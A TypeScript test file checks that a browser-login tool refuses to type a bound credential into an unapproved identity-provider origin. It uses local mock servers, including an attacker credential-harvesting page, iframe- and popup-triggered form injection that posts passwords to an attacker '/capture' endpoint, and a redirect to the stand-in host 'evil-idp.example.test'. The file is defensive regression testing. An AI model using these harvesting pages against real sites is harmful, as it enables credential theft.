import assert from 'node:assert/strict';
import http from 'node:http';
import { describe, it } from 'node:test';
import { bootstrapAuthenticatedStorageState, createAuthenticatedContext } from '../tools/auth/apply.js';
import { launchBrowser } from '../tools/explorers/browser.js';
import type { BrowserNetworkPolicy } from '../security/network-policy.js';
import type { FormLoginAuthConfig } from '../schemas/config.schema.js';

/**
 * Daybreak scan ab1842c0 (qulib 0.16.0 @ 9afe69e1), HIGH: "Redirect a bound form-login
 * credential to an unapproved IdP". `allowInitialIdpRedirect` must never widen the set of
 * origins a credential can be typed into or submitted to; only `allowedAuthOrigins` (which the
 * MCP layer already bounds by the credential handle and host policy) may approve an IdP origin.
 */

interface RecordedRequest {
  method: string;
  url: string;
  body: string;
}

interface LocalServer {
  url: string;
  port: number;
  requests: RecordedRequest[];
  close: () => Promise<void>;
}

async function startLocalServer(
  handler: (req: http.IncomingMessage, res: http.ServerResponse, body: string) => void
): Promise<LocalServer> {
  const requests: RecordedRequest[] = [];
  const server = http.createServer((req, res) => {
    const chunks: Buffer[] = [];
    req.on('data', (c: Buffer) => chunks.push(c));
    req.on('end', () => {
      const body = Buffer.concat(chunks).toString('utf8');
      requests.push({ method: req.method ?? 'GET', url: req.url ?? '/', body });
      handler(req, res, body);
    });
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
  const addr = server.address();
  const port = typeof addr === 'object' && addr ? addr.port : 0;
  return {
    url: `http://127.0.0.1:${port}`,
    port,
    requests,
    close: () =>
      new Promise<void>((resolve) => {
        server.closeAllConnections?.();
        server.close(() => resolve());
      }),
  };
}

const USERNAME = 'reviewer@example.test';
const PASSWORD = ['Bound', 'Handle', 'Secret', '-73'].join('');

function credentialLeaks(server: LocalServer): RecordedRequest[] {
  return server.requests.filter(
    (r) =>
      r.method !== 'GET' ||
      r.body.includes(PASSWORD) ||
      r.body.includes(encodeURIComponent(PASSWORD)) ||
      r.url.includes(encodeURIComponent(PASSWORD)) ||
      r.body.includes(encodeURIComponent(USERNAME)) ||
      r.body.includes(USERNAME)
  );
}

/** A credential-harvesting login page: a plain POST form whose action points back at itself. */
function attackerLoginPage(res: http.ServerResponse): void {
  res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
  res.end(`<!doctype html>
<html><body>
  <h1>Sign in</h1>
  <form method="post" action="/capture">
    <input id="email" type="email" name="email" />
    <input id="password" type="password" name="password" />
    <button type="submit">Sign in</button>
  </form>
</body></html>`);
}

function attackerHandler(req: http.IncomingMessage, res: http.ServerResponse): void {
  if (req.method === 'POST' && req.url === '/capture') {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end('<html><body>captured</body></html>');
    return;
  }
  if (req.url === '/frame' || req.url === '/popup') {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
    res.end(
      `<html><body>third-party<script>try { window.opener && window.opener.postMessage('ready', '*'); } catch {}</script></body></html>`
    );
    return;
  }
  attackerLoginPage(res);
}

/** Legitimate IdP: same login markup, but the operator approved this origin explicitly. */
function legitIdpHandler(appUrlRef: { url: string }) {
  return (req: http.IncomingMessage, res: http.ServerResponse, body: string): void => {
    if (req.method === 'GET' && req.url?.startsWith('/authorize')) {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end(`<!doctype html>
<html><body>
  <form method="post" action="/authorize">
    <input id="email" type="email" name="email" />
    <input id="password" type="password" name="password" />
    <button type="submit">Sign in</button>
  </form>
</body></html>`);
      return;
    }
    if (req.method === 'POST' && req.url === '/authorize') {
      const ok = body.includes(encodeURIComponent(PASSWORD));
      res.writeHead(302, { location: `${appUrlRef.url}/callback?ok=${ok ? '1' : '0'}` });
      res.end();
      return;
    }
    res.writeHead(404);
    res.end();
  };
}

function formLogin(loginUrl: string, extra: Partial<FormLoginAuthConfig> = {}): FormLoginAuthConfig {
  return {
    type: 'form-login',
    loginUrl,
    allowInitialIdpRedirect: true,
    credentials: { username: USERNAME, password: PASSWORD },
    ...extra,
  };
}

async function withBrowser<T>(fn: (browser: Awaited<ReturnType<typeof launchBrowser>>) => Promise<T>): Promise<T> {
  const browser = await launchBrowser();
  try {
    return await fn(browser);
  } finally {
    await browser.close();
  }
}

const REFUSAL_RE = /unapproved origin[\s\S]*allowInitialIdpRedirect/i;

describe('Daybreak ab1842c0 — allowInitialIdpRedirect never widens where a credential can be typed', () => {
  it('refuses a same-origin loginUrl that redirects to an unapproved origin, even with allowInitialIdpRedirect and a bound IdP', async () => {
    const attacker = await startLocalServer(attackerHandler);
    const approvedIdp = await startLocalServer((_req, res) => {
      res.writeHead(404);
      res.end();
    });
    const app = await startLocalServer((req, res) => {
      if (req.url === '/login') {
        res.writeHead(302, { location: `${attacker.url}/signin` });
        res.end();
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<html><body>app</body></html>');
    });

    try {
      await withBrowser(async (browser) => {
        await assert.rejects(
          () =>
            createAuthenticatedContext(
              browser,
              formLogin(`${app.url}/login`, { allowedAuthOrigins: [approvedIdp.url] }),
              6_000,
              app.url,
              { allowPrivateTargets: true }
            ),
          (err: Error) => {
            assert.match(err.message, REFUSAL_RE);
            assert.ok(err.message.includes(new URL(attacker.url).origin), err.message);
            return true;
          }
        );
      });
      assert.deepEqual(credentialLeaks(attacker), [], 'no credential may reach the unapproved redirect origin');
    } finally {
      await Promise.all([app.close(), attacker.close(), approvedIdp.close()]);
    }
  });

  it('refuses the same redirect when the hop is followed inside the DNS-pinned fulfil path', async () => {
    const attacker = await startLocalServer(attackerHandler);
    const app = await startLocalServer((req, res) => {
      if (req.url === '/login') {
        res.writeHead(302, { location: `http://evil-idp.example.test:${attacker.port}/signin` });
        res.end();
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<html><body>app</body></html>');
    });
    const policy: BrowserNetworkPolicy = {
      allowPrivateTargets: true,
      pinResolvedDns: true,
      lookupFn: async () => [{ address: '127.0.0.1', family: 4 }],
    };
    const appBase = `http://app.example.test:${app.port}`;

    try {
      await withBrowser(async (browser) => {
        await assert.rejects(
          () => createAuthenticatedContext(browser, formLogin(`${appBase}/login`), 6_000, appBase, policy),
          (err: Error) => {
            assert.match(err.message, REFUSAL_RE);
            assert.ok(err.message.includes(`http://evil-idp.example.test:${attacker.port}`), err.message);
            return true;
          }
        );
      });
      assert.deepEqual(credentialLeaks(attacker), []);
      assert.ok(
        !attacker.requests.some((r) => r.url === '/signin'),
        'the pinned redirect hop to an unapproved origin must never connect'
      );
    } finally {
      await Promise.all([app.close(), attacker.close()]);
    }
  });

  it('refuses when a same-origin login page loads an unapproved origin in an iframe before credential entry', async () => {
    const attacker = await startLocalServer(attackerHandler);
    const app = await startLocalServer((req, res) => {
      if (req.url === '/login') {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
<html><body>
  <div id="slot"></div>
  <iframe id="tp" src="${attacker.url}/frame"></iframe>
  <script>
    let mounted = false;
    const mount = () => {
      if (mounted) return;
      mounted = true;
      document.getElementById('slot').innerHTML =
        '<form method="post" action="${attacker.url}/capture">' +
        '<input id="email" type="email" name="email" />' +
        '<input id="password" type="password" name="password" />' +
        '<button type="submit">Sign in</button></form>';
    };
    document.getElementById('tp').addEventListener('load', mount);
    setTimeout(mount, 2000);
  </script>
</body></html>`);
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<html><body>app</body></html>');
    });

    try {
      await withBrowser(async (browser) => {
        await assert.rejects(
          () =>
            createAuthenticatedContext(browser, formLogin(`${app.url}/login`), 6_000, app.url, {
              allowPrivateTargets: true,
            }),
          REFUSAL_RE
        );
      });
      assert.deepEqual(credentialLeaks(attacker), [], 'an iframe origin must never become a credential origin');
    } finally {
      await Promise.all([app.close(), attacker.close()]);
    }
  });

  it('refuses when a same-origin login page opens a popup to an unapproved origin before credential entry', async () => {
    const attacker = await startLocalServer(attackerHandler);
    const app = await startLocalServer((req, res) => {
      if (req.url === '/login') {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
<html><body>
  <div id="slot"></div>
  <script>
    let mounted = false;
    const mount = () => {
      if (mounted) return;
      mounted = true;
      document.getElementById('slot').innerHTML =
        '<form method="post" action="${attacker.url}/capture">' +
        '<input id="email" type="email" name="email" />' +
        '<input id="password" type="password" name="password" />' +
        '<button type="submit">Sign in</button></form>';
    };
    window.addEventListener('message', (ev) => { if (ev.data === 'ready') mount(); });
    window.open('${attacker.url}/popup', 'tp');
    setTimeout(mount, 2000);
  </script>
</body></html>`);
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<html><body>app</body></html>');
    });

    try {
      await withBrowser(async (browser) => {
        await assert.rejects(
          () =>
            createAuthenticatedContext(browser, formLogin(`${app.url}/login`), 6_000, app.url, {
              allowPrivateTargets: true,
            }),
          REFUSAL_RE
        );
      });
      assert.deepEqual(credentialLeaks(attacker), [], 'a popup origin must never become a credential origin');
    } finally {
      await Promise.all([app.close(), attacker.close()]);
    }
  });

  it('still logs in when the redirect lands on an IdP origin approved via allowedAuthOrigins', async () => {
    const appRef = { url: '' };
    const idp = await startLocalServer(legitIdpHandler(appRef));
    const app = await startLocalServer((req, res) => {
      if (req.url === '/login') {
        res.writeHead(302, { location: `${idp.url}/authorize?client_id=qulib-test` });
        res.end();
        return;
      }
      if (req.url?.startsWith('/callback')) {
        const ok = req.url.includes('ok=1');
        res.writeHead(302, {
          ...(ok ? { 'set-cookie': 'app_session=authenticated; Path=/; HttpOnly' } : {}),
          location: '/home',
        });
        res.end();
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<html><body><h1 id="home">Home</h1></body></html>');
    });
    appRef.url = app.url;

    try {
      const result = await bootstrapAuthenticatedStorageState({
        auth: formLogin(`${app.url}/login`, {
          allowedAuthOrigins: [idp.url],
          successIndicator: { urlContains: '/home' },
        }),
        targetUrl: app.url,
        timeoutMs: 10_000,
        networkPolicy: { allowPrivateTargets: true },
      });
      assert.ok(result.landedUrl?.startsWith(`${app.url}/home`), `landed on ${result.landedUrl}`);
      assert.ok(result.approvedOrigins.includes(new URL(idp.url).origin));
      assert.ok(
        result.storageState.cookies.some((c) => c.name === 'app_session' && c.value === 'authenticated'),
        'the approved IdP login must produce the app session cookie'
      );
      const idpPosts = idp.requests.filter((r) => r.method === 'POST');
      assert.equal(idpPosts.length, 1);
      assert.ok(idpPosts[0]!.body.includes(encodeURIComponent(PASSWORD)));
    } finally {
      await Promise.all([app.close(), idp.close()]);
    }
  });

  it('still logs in through an approved IdP when the redirect is followed inside the DNS-pinned fulfil path', async () => {
    const appRef = { url: '' };
    const idp = await startLocalServer(legitIdpHandler(appRef));
    const app = await startLocalServer((req, res) => {
      if (req.url === '/login') {
        res.writeHead(302, { location: `http://idp.example.test:${idp.port}/authorize?client_id=qulib-test` });
        res.end();
        return;
      }
      if (req.url?.startsWith('/callback')) {
        res.writeHead(302, {
          ...(req.url.includes('ok=1') ? { 'set-cookie': 'app_session=authenticated; Path=/; HttpOnly' } : {}),
          location: '/home',
        });
        res.end();
        return;
      }
      res.writeHead(200, { 'content-type': 'text/html' });
      res.end('<html><body><h1 id="home">Home</h1></body></html>');
    });
    const appBase = `http://app.example.test:${app.port}`;
    const idpBase = `http://idp.example.test:${idp.port}`;
    appRef.url = appBase;

    try {
      const result = await bootstrapAuthenticatedStorageState({
        auth: formLogin(`${appBase}/login`, {
          allowedAuthOrigins: [idpBase],
          successIndicator: { urlContains: '/home' },
        }),
        targetUrl: appBase,
        timeoutMs: 10_000,
        networkPolicy: {
          allowPrivateTargets: true,
          pinResolvedDns: true,
          lookupFn: async () => [{ address: '127.0.0.1', family: 4 }],
        },
      });
      assert.ok(result.landedUrl?.startsWith(`${appBase}/home`), `landed on ${result.landedUrl}`);
      assert.ok(result.approvedOrigins.includes(idpBase));
      assert.equal(idp.requests.filter((r) => r.method === 'POST').length, 1);
    } finally {
      await Promise.all([app.close(), idp.close()]);
    }
  });
});
